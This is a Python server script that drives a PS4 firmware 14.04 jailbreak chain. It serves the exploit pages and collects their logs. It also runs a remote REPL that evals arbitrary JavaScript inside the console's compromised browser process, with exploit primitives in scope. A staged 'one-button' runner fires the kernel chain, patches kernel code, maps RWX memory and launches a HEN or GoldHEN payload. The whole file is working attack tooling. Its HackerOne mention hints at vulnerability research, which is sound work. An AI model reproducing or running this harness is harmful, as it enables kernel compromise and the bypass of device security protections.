#!/usr/bin/env python3
"""
Serve the FW 14.04 one-button HEN page and capture its log.

    python serve_zrm.py            # then open the printed URL on the PS4

`python -m http.server` answers POST with 501, so every log line the chain
sends is lost and the run looks silent. chain_lapse.js reports progress with

    POST t   (application/x-www-form-urlencoded)
    PS4-S4Q&tag=<tag>&detail=<detail>

This accepts those, prints them live, and writes them to zrm_log.txt.

Two things worth knowing before you run it:

  * Add ?verbose=1 to the URL. Without it the chain runs its log lines
    through terse(), which truncates at the first sentence break and caps
    them at 140 characters. With it you get the full text.

  * The page declares manifest="cache.appcache", so the console will keep
    serving the cached copy until the manifest itself changes. Edit any
    chain file without touching the manifest and the PS4 runs the old one.
    Pass --bump to rewrite the build comment and force a re-download.
"""

import hashlib
import http.server
import socketserver
import socket
import sys
import os
import re
import json
import time
import datetime
import urllib.parse
import queue
import threading

PORT = 1992
if "--port" in sys.argv:            # so it can run beside serve_zrm.py
    PORT = int(sys.argv[sys.argv.index("--port") + 1])
ROOT = os.path.dirname(os.path.abspath(__file__))
LOG = os.path.join(ROOT, "zrm_log.txt")

# Live REPL: commands are long-polled by the WebProcess (GET /cmd), eval'd
# there with the exploit primitive in scope, and their result POSTed back
# (POST /result). One established primitive, many commands.
#
# Two ways to submit a command:
#   * type it on this server's stdin
#   * open http://<ip>:1992/repl.html in a browser and type it there
#
# The browser console is the better one. stdin goes through the terminal's
# line discipline, which silently truncated a 340-character one-liner at
# ~325 chars and handed the WebProcess half an expression ("Unexpected end
# of script"). An HTTP POST body has no such limit, and it carries newlines,
# so multi-line commands work too.
CMDQ = queue.Queue()

# The command currently handed to the console but not yet answered. Kept so a
# page that dies mid-command does not take the command to the grave with it.
INFLIGHT = None
INFLIGHT_TS = 0.0
INFLIGHT_TTL = 300          # seconds before the same command is handed out again
INFLIGHT_TRIES = 0
INFLIGHT_MAX = 1           # hand a command out ONCE. Never re-deliver a fire.
# Unbounded re-delivery turned a probe that kills the page into an infinite
# loop: every fresh page pulled the same heavy command and died on it, so the
# console OOMed over and over with nothing queued by hand. Two attempts is
# enough to survive one page death; a command that kills twice is the problem.
INFLIGHT_LOCK = threading.Lock()

# Unix time of the last GET /cmd long-poll. The page polls continuously, so
# this is a free liveness signal: no command has to be queued to learn whether
# the console still has a page. 0 means nothing has ever polled.
LAST_POLL = 0.0

# Everything that happens - commands sent, results returned, chain log lines -
# in one ordered transcript the browser console replays and tails via GET /out.
FEED = []
FEED_CV = threading.Condition()


def feed_add(kind, text):
    with FEED_CV:
        FEED.append({"i": len(FEED), "k": kind, "t": text, "ts": now()})
        FEED_CV.notify_all()


# =======================================================================
# THE JB RUNNER.  GET /jb starts it, GET /jbstat reports it.
#
# This does NOT touch the bootstrap. chain_afunix.js long-polls GET /cmd,
# evals what it gets with the exploit primitive in scope, and POSTs the
# answer to /result -- and the /cmd route already refuses to hand out a
# second command while one is INFLIGHT. So a run is just: push a stage,
# wait for its result, check its gate, push the next.
#
# EVERY STEP BELOW IS THE EXACT TEXT THAT RAN ON THE CONSOLE on
# 2026-12-05, in the same order, with the same gate. Nothing here is new
# logic; it is that session turned into a button.
# =======================================================================
JB_LOCK = threading.Lock()
JB = {"state": "idle", "step": 0, "total": 7, "phase": "", "ok": None,
      "err": None, "steps": [], "started": None, "from": 1,
      "payload": None}

# (label, file-to-send or None, literal-to-send or None, gate substring)
# A gate is a substring that MUST appear in that step's result, or the run
# stops. "ok" is never assumed from the absence of an exception: the
# console's own answer has to say so.
# {P} and {k} are filled per run: payload "hen" or "goldhen" (default hen).
JB_STAGES = [
    ("kernel chain + .text patches", "stages/01_fire_bh.js", None,
     ('"JLE":true', '"bad":0,"sy_call":true')),
    ("safe-exit gate",   None,
     '(function(){return JSON.stringify({safe:window.__SR_SAFE===true,'
     'verdict:(window.__SR&&window.__SR.VERDICT)||null});})()',
     '"verdict":"SAFE-TO-DIE"'),
    ("{P} loader",       "stages/02_hen_def.js", None, "H4 ready"),
    ("payload allowlist", None, "H4.load('{k}')",    '"passed":true'),
    ("map RWX + copy",    None, "H4.mapit()",       '"spotBad":0'),
    ("byte read-back",    None, "H4.check()",       '"ready":true'),
    ("launch",            None, "H4.go('LAUNCH')",  '"started":true'),
]


def jb_wait_result(from_index, timeout):
    """Block until a 'res' entry lands at or after from_index."""
    deadline = time.time() + timeout
    while True:
        with FEED_CV:
            for e in FEED[from_index:]:
                if e["k"] == "res":
                    return e["t"]
            left = deadline - time.time()
            if left <= 0:
                return None
            FEED_CV.wait(timeout=min(left, 1.0))


def jb_cands(raw):
    """Every form the console's answer could have arrived in.

    A step whose JS returns an OBJECT reaches us as that object's JSON, so
    a gate like '"JLE":true' matches the raw body. A step whose JS returns
    a STRING (every JSON.stringify(...) stage does) is JSON-encoded ONE MORE
    TIME by the page, so the body is '"{\\"passed\\":true}"' -- every quote
    backslashed, and the same gate is absent. Unwrap the string layers and
    gate on the union, so a gate is written once in the shape the JS
    produced it.
    """
    out = [raw]
    s = raw
    for _ in range(4):
        t = s.strip()
        if len(t) < 2 or t[0] != '"' or t[-1] != '"':
            break
        try:
            s = json.loads(t)
        except Exception:
            break
        if not isinstance(s, str):
            break
        out.append(s)
    return out


def jb_thread(start=1, payload="hen"):
    global JB
    pl = "GOLDHEN" if payload == "goldhen" else "HEN"
    for n, (label, path, lit, gate) in enumerate(JB_STAGES, 1):
        if n < start:
            continue
        label = label.replace("{P}", pl)
        if lit is not None:
            lit = lit.replace("{k}", payload)
        if path is not None:
            fp = os.path.join(ROOT, path.replace("/", os.sep))
            try:
                body = open(fp, encoding="utf-8").read()
            except Exception as ex:
                with JB_LOCK:
                    JB["state"] = "failed"
                    JB["err"] = "cannot read %s: %s" % (path, ex)
                    JB["ok"] = False
                return
            sent = body
            if n == 1:
                # The console's REPL POSTs JSON.stringify(eval-result), and the
                # fire returns the whole RA tree -- too big to stringify in the
                # WebProcess (b33's runner summarises it in-page for the same
                # reason). Wrap the stage so the answer is the gate summary.
                sent = ("(function(){var __st=(\n" + body + "\n);"
                        "var __z=__st&&__st.Z;"
                        "var __ra=__z&&(__z.RAref||(__z.I_phys&&__z.I_phys.RA));"
                        "var __k=__ra&&__ra.KXW;"
                        "var __ae=__k&&__k.after_evict;"
                        "var __sr=window.__SR||null;"
                        "return JSON.stringify({JLE:!!(__k&&__k.JLE===true),"
                        "bad:__ae?__ae.bad:-1,"
                        "sy_call:!!(__ae&&__ae.sy_call===true),"
                        "verdict:__sr?__sr.VERDICT:null,"
                        "uid:__st?__st.uid:null,"
                        "FATAL:(__st&&__st.FATAL)||null,"
                        "HALTED:(__st&&(__st.HALTED||(__z&&__z.HALTED)))||null,"
                        "gate:!!(__z&&__z.F_GATE),"
                        "alreadyPatched:!!(__ra&&__ra.KX&&__ra.KX.alreadyPatchedAll)});"
                        "})()")
        else:
            sent = lit
        with JB_LOCK:
            JB["step"] = n
            JB["phase"] = label
            JB["state"] = "running"
        feed_add("log", "JB%d-SEND  %s  (%d B)" % (n, label, len(sent)))
        print("%s  %sJB %d/%d%s  %s" % (now(), C.MAG + C.B, n,
                                        len(JB_STAGES), C.R, label))
        mark = len(FEED)
        CMDQ.put(sent)
        # the fire walks the whole kernel; it took ~200 s on hardware
        res = jb_wait_result(mark, 600 if path else 180)
        if res is None:
            with JB_LOCK:
                JB["state"] = "failed"
                JB["err"] = "step %d (%s) returned nothing" % (n, label)
                JB["ok"] = False
                JB["steps"].append({"n": n, "label": label, "ok": False,
                                    "res": None})
            feed_add("log", "JB%d-TIMEOUT  %s" % (n, label))
            return
        gates = gate if isinstance(gate, tuple) else (gate,)
        cands = jb_cands(res)
        good = all(any(g in c for c in cands) for g in gates)
        with JB_LOCK:
            JB["steps"].append({"n": n, "label": label, "ok": good,
                                "gate": gate, "res": res[:400]})
        feed_add("log", "JB%d-%s  %s  gate %r %s"
                 % (n, "OK" if good else "GATE-FAILED", label, gate,
                    "present" if good else "ABSENT"))
        print("%s  %sJB %d/%d%s  %s  gate %s"
              % (now(), (C.GRN if good else C.RED) + C.B, n, len(JB_STAGES),
                 C.R, label, "OK" if good else "FAILED"))
        if not good:
            with JB_LOCK:
                JB["state"] = "failed"
                JB["ok"] = False
                JB["err"] = ("step %d (%s): the console's answer does not "
                             "contain %r -- stopping before the next step"
                             % (n, label, gate))
            return
    with JB_LOCK:
        JB["state"] = "done"
        JB["ok"] = True
        JB["phase"] = pl + " launched"
    feed_add("log", "JB-DONE  all 7 gates passed; %s thread started" % pl)
    print("%s  %sJB DONE%s  all 7 gates passed" % (now(), C.GRN + C.B, C.R))


class C:
    if sys.platform == "win32":
        os.system("")
    R, B, D = "\033[0m", "\033[1m", "\033[2m"
    RED, GRN, YEL, BLU, CYN, MAG = ("\033[91m", "\033[92m", "\033[93m",
                                    "\033[94m", "\033[96m", "\033[95m")


def now():
    return datetime.datetime.now().strftime("%H:%M:%S")


def lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(0.2)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


# Tags the chain uses carry their own severity; colour by what they say
# rather than guessing from position in the run.
def colour_for(tag, detail):
    t = (str(tag) + " " + str(detail)).lower()
    if re.search(r"\bfail|error|abort|refus|denied|bad\b|not found|missing", t):
        return C.RED
    if re.search(r"\bok\b|success|done|achieved|jailbroken|escalat|root|patched", t):
        return C.GRN
    if re.search(r"\bwarn|retry|attempt|slow|skip", t):
        return C.YEL
    return C.CYN


class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **kw):
        super().__init__(*a, directory=ROOT, **kw)

    def log_message(self, fmt, *args):
        # Static hits are noise once the cache is warm; keep them dim and
        # out of the way so the chain's own log stands out.
        msg = fmt % args
        if "POST" in msg:
            return
        sys.stdout.write("%s%s  %s%s\n" % (C.D, now(), msg, C.R))

    def guess_type(self, path):
        if path.endswith(".appcache"):
            return "text/cache-manifest"
        return super().guess_type(path)

    # The fw14 entry path (h.html / h1_webprocess.html / repl.html) declares NO
    # manifest= , so appcache is not what makes an edited chain file go stale
    # there -- the ordinary HTTP cache is. ps4_offsets.js is the file that keeps
    # getting edited (a 13.50 block, then 14.02, now 14.04) and it is the one
    # whose staleness is silent: the chain prints "no offsets for this firmware"
    # or, worse, runs the previous firmware's table. Serve the whole fw14 path
    # no-store so a reload always re-reads it.
    #
    # Deliberately NOT applied to index.html / run_lapse.html / run_poops.html /
    # chain_lapse.js / chain_poops.js: those ARE manifest-listed, and some
    # WebKit builds refuse to put a no-store response into an appcache group.
    NO_STORE = ("h.html", "h1_webprocess.html", "repl.html", "go.html",
                "chain_afunix.js", "ps4_offsets.js",
                # the JB page and its stages: a cached copy of any of
                # these silently runs an older build than the one on disk
                "index.html", "core.js",
                "01_fire_bh.js", "02_hen_def.js",
                "hen_1404_v2.bin", "goldhen_b19.bin")

    def end_headers(self):
        # The manifest must never be stale-cached by an intermediary, or the
        # console will not notice a rebuilt chain.
        if self.path.endswith(".appcache"):
            self.send_header("Cache-Control", "no-cache, no-store, must-revalidate")
        else:
            name = self.path.split("?", 1)[0].rsplit("/", 1)[-1]
            # a bare GET / is the JB page too, and an empty basename
            # would otherwise slip past the list and be cached
            if name == "":
                name = "index.html"
            if name in self.NO_STORE:
                self.send_header("Cache-Control", "no-cache, no-store, must-revalidate")
                self.send_header("Pragma", "no-cache")
                self.send_header("Expires", "0")
        super().end_headers()

    def send_json(self, obj):
        b = json.dumps(obj).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        try:
            self.wfile.write(b)
        except Exception:
            pass

    def do_GET(self):
        route = self.path.split("?", 1)[0].lstrip("/")

        # Transcript tail for the browser console. Long-polls so the page shows
        # a result the instant the PS4 posts it, without hammering the server.
        if route == "out":
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            try:
                since = int((q.get("since") or ["0"])[0])
            except ValueError:
                since = 0
            deadline = time.time() + 20
            with FEED_CV:
                # A restarted server has a shorter FEED than the page remembers;
                # rewinding to 0 replays rather than hanging forever.
                if since > len(FEED):
                    since = 0
                while len(FEED) <= since and time.time() < deadline:
                    FEED_CV.wait(timeout=1.0)
                items = FEED[since:]
            self.send_json({"n": since + len(items), "items": items,
                            "pending": CMDQ.qsize()})
            return

        # Long-poll for the next REPL command. 204 when idle so the WebProcess
        # just re-polls; a real command comes back as text/plain 200.
        if route == "cmd":
            # A command must survive the WebProcess dying between the GET that
            # takes it and the POST that answers it.
            #
            # CMDQ.get() REMOVES the command. The console OOMs on roughly every
            # other load of a 40MB page, so a page that had just taken a command
            # died before running it and the command vanished with no trace in
            # the transcript beyond its "cmd" line -- four probes were lost that
            # way and each looked like the kernel refusing to answer.
            #
            # Hold the command in INFLIGHT until /result clears it; re-deliver
            # the same text if no result has come back within INFLIGHT_TTL.
            global INFLIGHT, INFLIGHT_TS, INFLIGHT_TRIES, LAST_POLL
            now_s = time.time()
            LAST_POLL = now_s
            with INFLIGHT_LOCK:
                if (INFLIGHT is not None and now_s - INFLIGHT_TS > INFLIGHT_TTL
                        and INFLIGHT_TRIES >= INFLIGHT_MAX):
                    print("%s  %sdrop%s after %d attempts: %s"
                          % (now(), C.RED + C.B, C.R, INFLIGHT_TRIES, INFLIGHT[:60]))
                    feed_add("log", "CMD-DROPPED  killed the page %d times, not resent"
                             % INFLIGHT_TRIES)
                    INFLIGHT = None
                    INFLIGHT_TRIES = 0
                if INFLIGHT is not None and now_s - INFLIGHT_TS > INFLIGHT_TTL:
                    cmd = INFLIGHT
                    INFLIGHT_TS = now_s
                    INFLIGHT_TRIES += 1
                    print("%s  %sre-deliver%s (no result in %ds) %s"
                          % (now(), C.YEL + C.B, C.R, INFLIGHT_TTL, cmd[:70]))
                    feed_add("log", "CMD-REDELIVERED           %s" % cmd[:120])
                    b = cmd.encode("utf-8", "replace")
                    self.send_response(200)
                    self.send_header("Content-Type", "text/plain")
                    self.send_header("Content-Length", str(len(b)))
                    self.end_headers()
                    try:
                        self.wfile.write(b)
                    except Exception:
                        pass
                    return
                busy = INFLIGHT is not None
            if busy:
                # a command is out and still inside its TTL; do not hand out a
                # second one, or two pages race the same primitive
                self.send_response(204)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            try:
                cmd = CMDQ.get(timeout=25)
            except queue.Empty:
                self.send_response(204)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            with INFLIGHT_LOCK:
                INFLIGHT = cmd
                INFLIGHT_TS = time.time()
                INFLIGHT_TRIES = 1
            b = cmd.encode("utf-8", "replace")
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            try:
                self.wfile.write(b)
            except Exception:
                pass
            return
        # GET /flush -- drop every queued command AND anything in flight.
        # No restart, so the page keeps its chain. Must live below the
        # `global` at the cmd route: `global` is function-scoped and a
        # second declaration after a use is a SyntaxError.
        # GET /stat -- passive liveness. Reports how long ago the page last
        # long-polled /cmd. Sends nothing to the console.
        # GET /jb -- start the one-button run. Idempotent while running:
        # a second press is refused rather than queueing the chain twice.
        if route == "jb":
            with JB_LOCK:
                busy = JB["state"] == "running"
                done = JB["state"] == "done"
            if busy or done:
                self.send_json({"ok": False, "state": JB["state"],
                                "why": "already " + JB["state"]})
                return
            with JB_LOCK:
                JB["state"] = "running"
                JB["step"] = 0
                JB["phase"] = "starting"
                JB["ok"] = None
                JB["err"] = None
                JB["steps"] = []
                JB["started"] = now()
            start = 1
            payload = "hen"
            q = self.path.split("?", 1)[1] if "?" in self.path else ""
            m = re.search(r"(?:^|&)payload=(goldhen|hen)\b", q)
            if m:
                payload = m.group(1)
            m = re.search(r"(?:^|&)from=(\d+)", q)
            if m:
                start = max(1, min(len(JB_STAGES), int(m.group(1))))
            with JB_LOCK:
                JB["from"] = start
                JB["payload"] = payload
            threading.Thread(target=jb_thread, args=(start, payload),
                             daemon=True).start()
            self.send_json({"ok": True, "state": "running", "from": start,
                            "payload": payload, "total": len(JB_STAGES)})
            return

        # GET /jbstat -- progress for the console's own screen, plus the
        # tail of the transcript so the evidence is visible on the TV.
        if route == "jbstat":
            with JB_LOCK:
                j = dict(JB)
                j["steps"] = list(JB["steps"])
            with FEED_CV:
                tail = [e["t"] for e in FEED[-14:] if e["k"] == "log"]
            age = (time.time() - LAST_POLL) if LAST_POLL else None
            j["page_alive"] = bool(age is not None and age < 32)
            j["tail"] = tail
            self.send_json(j)
            return

        # GET /ulprobe -- the userland probe button. Pushes the bootstrap's
        # own WebProcess proof (h1Proof, defined in chain_afunix.js before the
        # REPL) down the /cmd queue and reports what came back. Userland only:
        # a fresh page buffer is written and restored, getpid/getuid go through
        # genuine libkernel stubs, no device ioctl, no kernel call.
        if route == "ulprobe":
            with JB_LOCK:
                busy = JB["state"] == "running"
            if busy:
                self.send_json({"ok": False, "why": "JB run in progress"})
                return
            mark = len(FEED)
            CMDQ.put("h1Proof()")
            feed_add("cmd", "h1Proof()")
            print("%s  %sUL-PROBE%s sent h1Proof()" % (now(), C.CYN + C.B, C.R))
            res = jb_wait_result(mark, 60)
            if res is None:
                feed_add("log", "UL-PROBE-TIMEOUT  no answer in 60 s")
                self.send_json({"ok": False,
                                "why": "no answer from the WebProcess in 60 s"})
                return
            obj = None
            for c in jb_cands(res):
                try:
                    v = json.loads(c)
                except Exception:
                    continue
                if isinstance(v, dict) and "passed" in v:
                    obj = v
                    break
            passed = bool(obj.get("passed")) if obj is not None else False
            self.send_json({"ok": True, "passed": passed,
                            "result": obj if obj is not None else res[:400]})
            return

        # GET /prorecon -- PS4 Pro DMEM + physical memory recon. Read-only:
        # maps the DMEM free-block layout, gate bands, prime lanes, and PA
        # validation. Writes nothing to kernel memory. 120s timeout because
        # the bisection is ~1200 ioctls.
        if route == "prorecon":
            with JB_LOCK:
                busy = JB["state"] == "running"
            if busy:
                self.send_json({"ok": False, "why": "JB run in progress"})
                return
            recon_path = os.path.join(ROOT, "stages", "00_pro_recon.js")
            try:
                recon_body = open(recon_path, encoding="utf-8").read()
            except Exception as ex:
                self.send_json({"ok": False,
                                "why": "cannot read 00_pro_recon.js: %s" % ex})
                return
            mark = len(FEED)
            CMDQ.put(recon_body)
            feed_add("cmd", "PRO-RECON (stages/00_pro_recon.js)")
            print("%s  %sPRO-RECON%s sent 00_pro_recon.js (%d bytes)"
                  % (now(), C.CYN + C.B, C.R, len(recon_body)))
            res = jb_wait_result(mark, 120)
            if res is None:
                feed_add("log", "PRO-RECON-TIMEOUT  no answer in 120 s")
                self.send_json({"ok": False,
                                "why": "no answer from the WebProcess in 120 s"})
                return
            obj = None
            for c in jb_cands(res):
                try:
                    v = json.loads(c)
                except Exception:
                    continue
                if isinstance(v, dict) and "stage" in v:
                    obj = v
                    break
            self.send_json({"ok": True,
                            "result": obj if obj is not None else res[:2000]})
            return

        # GET /prosweep -- fine-grain DMEM sweep for PS4 Pro. Probes every
        # block in the critical zones that would unlock the blockpool gate.
        # Read-only, ~4000 ioctls, 180s timeout.
        if route == "prosweep":
            with JB_LOCK:
                busy = JB["state"] == "running"
            if busy:
                self.send_json({"ok": False, "why": "JB run in progress"})
                return
            sweep_path = os.path.join(ROOT, "stages", "00_pro_sweep.js")
            try:
                sweep_body = open(sweep_path, encoding="utf-8").read()
            except Exception as ex:
                self.send_json({"ok": False,
                                "why": "cannot read 00_pro_sweep.js: %s" % ex})
                return
            mark = len(FEED)
            CMDQ.put(sweep_body)
            feed_add("cmd", "PRO-SWEEP (stages/00_pro_sweep.js)")
            print("%s  %sPRO-SWEEP%s sent 00_pro_sweep.js (%d bytes)"
                  % (now(), C.YEL + C.B, C.R, len(sweep_body)))
            res = jb_wait_result(mark, 180)
            if res is None:
                feed_add("log", "PRO-SWEEP-TIMEOUT  no answer in 180 s")
                self.send_json({"ok": False,
                                "why": "no answer from the WebProcess in 180 s"})
                return
            obj = None
            for c in jb_cands(res):
                try:
                    v = json.loads(c)
                except Exception:
                    continue
                if isinstance(v, dict) and "stage" in v:
                    obj = v
                    break
            self.send_json({"ok": True,
                            "result": obj if obj is not None else res[:4000]})
            return

        # GET /poolforce -- open sacrificial blockpools to shift slab state
        # and re-check if any gate configuration opens up. 180s timeout.
        if route == "poolforce":
            with JB_LOCK:
                busy = JB["state"] == "running"
            if busy:
                self.send_json({"ok": False, "why": "JB run in progress"})
                return
            pf_path = os.path.join(ROOT, "stages", "00_pro_poolforce.js")
            try:
                pf_body = open(pf_path, encoding="utf-8").read()
            except Exception as ex:
                self.send_json({"ok": False,
                                "why": "cannot read 00_pro_poolforce.js: %s" % ex})
                return
            mark = len(FEED)
            CMDQ.put(pf_body)
            feed_add("cmd", "POOL-FORCE (stages/00_pro_poolforce.js)")
            print("%s  %sPOOL-FORCE%s sent 00_pro_poolforce.js (%d bytes)"
                  % (now(), C.YEL + C.B, C.R, len(pf_body)))
            res = jb_wait_result(mark, 180)
            if res is None:
                self.send_json({"ok": False,
                                "why": "no answer in 180 s"})
                return
            obj = None
            for c in jb_cands(res):
                try:
                    v = json.loads(c)
                except Exception:
                    continue
                if isinstance(v, dict) and "stage" in v:
                    obj = v
                    break
            self.send_json({"ok": True,
                            "result": obj if obj is not None else res[:4000]})
            return

        if route == "stat":
            age = (time.time() - LAST_POLL) if LAST_POLL else None
            self.send_json({"ok": True,
                            "last_poll_age": age,
                            "page_alive": bool(age is not None and age < 32),  # /cmd long-polls on a 25s timeout
                            "queued": CMDQ.qsize(),
                            "inflight": INFLIGHT[:120] if INFLIGHT else None,
                            "inflight_tries": INFLIGHT_TRIES,
                            "feed_len": len(FEED)})
            return

        if route == "flush":
            n = 0
            while True:
                try:
                    CMDQ.get_nowait()
                    n += 1
                except Exception:
                    break
            with INFLIGHT_LOCK:
                had = INFLIGHT
                INFLIGHT = None
                INFLIGHT_TRIES = 0
            print("%s  %sflush%s dropped %d queued, inflight=%s"
                  % (now(), C.RED + C.B, C.R, n, "yes" if had else "no"))
            feed_add("log", "CMD-FLUSHED  %d queued dropped, inflight %s"
                     % (n, "dropped" if had else "none"))
            self.send_json({"ok": True, "dropped": n,
                            "inflight_cleared": bool(had)})
            return

        return super().do_GET()

    def body(self):
        try:
            n = int(self.headers.get("Content-Length", 0))
        except ValueError:
            n = 0
        return self.rfile.read(n).decode("utf-8", "replace") if n > 0 else ""

    def do_POST(self):
        route = self.path.split("?", 1)[0].lstrip("/")

        # A command typed in the browser console. The whole body is one
        # command, newlines and all - no line-length ceiling, unlike stdin.
        if route == "send":
            cmd = self.body().strip()
            if cmd:
                CMDQ.put(cmd)
                feed_add("cmd", cmd)
                print("%s  %s>>%s %s" % (now(), C.CYN + C.B, C.R, cmd))
            self.send_json({"ok": bool(cmd), "pending": CMDQ.qsize()})
            return

        if route == "result":
            raw = self.body()
            global INFLIGHT, INFLIGHT_TRIES
            with INFLIGHT_LOCK:
                INFLIGHT = None
                INFLIGHT_TRIES = 0
            print("%s  %s<<%s %s" % (now(), C.MAG + C.B, C.R, raw))
            feed_add("res", raw)
            self.send_response(200)
            self.send_header("Content-Length", "2")
            self.end_headers()
            try:
                self.wfile.write(b"ok")
            except Exception:
                pass
            return
        if route != "t":
            self.send_response(404)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return

        raw = self.body()

        q = urllib.parse.parse_qs(raw, keep_blank_values=True)
        tag = (q.get("tag") or [""])[0]
        detail = (q.get("detail") or [""])[0]

        col = colour_for(tag, detail)
        line = "%s  %s%-28s%s %s" % (now(), col + C.B, tag[:28], C.R, detail)
        print(line)
        feed_add("log", "%-24s %s" % (tag, detail))

        with open(LOG, "a", encoding="utf-8") as fh:
            fh.write("%s\t%s\t%s\n" % (now(), tag, detail))

        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", "2")
        self.end_headers()
        try:
            self.wfile.write(b"ok")
        except Exception:
            pass


class Server(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def bump_manifest():
    """Re-hash every cached file, then rewrite the build stamp.

    The manifest already carried a `#<sha256>` comment beside each entry, but
    nothing ever recomputed them, so they drifted the moment a file changed and
    then quietly lied. That is not cosmetic. Appcache re-downloads only when the
    MANIFEST TEXT changes, so an edited file plus an untouched manifest means
    the console keeps serving its cached copy and the edit does not exist as far
    as the PS4 is concerned - which is exactly how a fresh ps4_offsets.js with a
    13.50 block got ignored while the log still said "no offsets".

    Recomputing the hashes makes the manifest change by itself whenever any file
    does, and turns silent drift into a printed report.
    """
    p = os.path.join(ROOT, "cache.appcache")
    if not os.path.isfile(p):
        print(C.RED + "  no cache.appcache here" + C.R)
        return
    txt = open(p, encoding="utf-8").read()

    changed, missing, same = [], [], 0
    out = []
    for line in txt.split("\n"):
        m = re.match(r"^(\S+?)(?:\s+#([0-9a-f]{64}))?\s*$", line)
        if (not m or not line.strip() or line.lstrip().startswith("#")
                or line.rstrip().endswith(":") or line.strip() == "*"
                or "CACHE MANIFEST" in line):
            out.append(line)
            continue
        entry, was = m.group(1), m.group(2)
        # "core.js?v=10" is the same file served under a cache-busting query.
        fp = os.path.join(ROOT, entry.split("?")[0].replace("/", os.sep))
        if not os.path.isfile(fp):
            missing.append(entry)
            out.append(line)
            continue
        h = hashlib.sha256(open(fp, "rb").read()).hexdigest()
        if was and was != h:
            changed.append(entry)
        elif was:
            same += 1
        out.append("%s #%s" % (entry, h))
    txt = "\n".join(out)

    stamp = datetime.datetime.now().strftime("%Y%m%d%H%M%S")
    if re.search(r"^# build .*$", txt, re.M):
        txt = re.sub(r"^# build .*$", "# build local-" + stamp, txt, count=1, flags=re.M)
    else:
        txt = txt.replace("CACHE MANIFEST", "CACHE MANIFEST\n# build local-" + stamp, 1)
    open(p, "w", encoding="utf-8").write(txt)
    print(C.GRN + "  manifest bumped -> local-%s" % stamp + C.R)
    print("  %d file(s) unchanged" % same)
    for e in changed:
        print(C.YEL + "  CHANGED  " + e + C.R)
    for e in missing:
        print(C.RED + "  MISSING  " + e + "   listed but not on disk" + C.R)
    if changed:
        print()
        print("  The console is holding an old copy of each CHANGED file. On the")
        print("  next load they must come back 200, not 304. If you still see 304,")
        print("  the console did not re-read the manifest - reload the page again.")


def main():
    if "--bump" in sys.argv:
        bump_manifest()

    ip = lan_ip()
    if "--ip" in sys.argv:
        pos = sys.argv.index("--ip")
        if pos + 1 >= len(sys.argv):
            raise SystemExit("--ip requires the PC LAN address reachable from the PS4")
        ip = sys.argv[pos + 1]
    print()
    print(C.CYN + C.B + "=" * 74 + C.R)
    print(C.CYN + C.B + "  zrm chain server" + C.R)
    print(C.CYN + "=" * 74 + C.R)
    print()
    print("  Open this short link on the PS4 browser:")
    print("      " + C.GRN + C.B + "http://%s:%d/index.html" % (ip, PORT) + C.R)
    print()
    print("  " + C.D + "?verbose=1 stops the chain truncating its log lines" + C.R)
    print("  " + C.D + "If VPN auto-detection is wrong, restart with --ip <PC-LAN-IP>." + C.R)
    print("  " + C.D + "root: " + ROOT + C.R)
    print("  " + C.D + "log:  " + LOG + C.R)
    # Bind every executable input needed for a claimed FW14 full-chain run to
    # the same transcript.  Merely serving a payload is not proof it executed,
    # but omitting its identity would make a later proof impossible to audit.
    proof_files = ("h.html", "h1_webprocess.html", "a.html", "repl.html",
                   "chain_afunix.js", "core.js", "mem.js",
                   "int64.js", "ps4_offsets.js", "patches/1400.bin",
                   "patches/hen.bin", "payload.bin")
    proof_hashes = []
    for name in proof_files:
        path = os.path.join(ROOT, name)
        if os.path.isfile(path):
            with open(path, "rb") as pf:
                digest = hashlib.sha256(pf.read()).hexdigest()
            proof_hashes.append((name, digest))
    # Which firmware rows does the ps4_offsets.js on disk actually carry? A run
    # that ends in "no offsets for this firmware" is otherwise indistinguishable
    # from a run against a console nobody added a row for.
    try:
        _txt = open(os.path.join(ROOT, "ps4_offsets.js"), encoding="utf-8").read()
        _rows = sorted(set(re.findall(r'PS4\["(\d+\.\d+)"\]', _txt))
                       | set(re.findall(r'^\s*"(\d+\.\d+)":', _txt, re.M)))
        print("  " + C.D + "offset rows on disk: " + " ".join(_rows) + C.R)
    except Exception as _e:
        print("  " + C.RED + "could not read ps4_offsets.js: %s" % _e + C.R)
    print("  " + C.D + "chain evidence SHA-256:" + C.R)
    for name, digest in proof_hashes:
        print("  " + C.D + "  " + name + "  " + digest + C.R)
    print()
    print("  " + C.D + "Edited a chain file? Run with --bump, or the console"
          + " keeps serving" + C.R)
    print("  " + C.D + "the copy it already cached." + C.R)
    print()
    print(C.D + "  Ctrl+C to stop" + C.R)
    print(C.CYN + "=" * 74 + C.R)
    print()

    with open(LOG, "a", encoding="utf-8") as fh:
        fh.write("\n=== run %s ===\n" % datetime.datetime.now().isoformat(timespec="seconds"))
        for name, digest in proof_hashes:
            fh.write("ARTIFACT-SHA256\t%s\t%s\n" % (name, digest))

    print("  " + C.MAG + C.B + "OPTIONAL LIVE REPL" + C.R)
    print("      1. on the PS4 browser open   " + C.B + "http://%s:%d/h1_webprocess.html?repl=1&verbose=1&h1=1&slots=5000000&primattempts=1" % (ip, PORT) + C.R)
    print("      2. on THIS machine's browser open   "
          + C.GRN + C.B + "http://%s:%d/repl.html?v=fw1400-lowmem1" % (ip, PORT) + C.R)
    print("  " + C.D + "Type JS in that page; it is eval'd in the PS4 WebProcess and the"
          + " result comes back." + C.R)
    print("  " + C.GRN + C.B + "safe HackerOne command: h1Proof()" + C.R)
    print("  " + C.D + "in scope: h1Proof,sc,scRaw,callAddr,p,alloc,int64,SYS,off,libkernelBase,"
          + "dceopen(),dceop(op,id),r8,r4," + C.R)
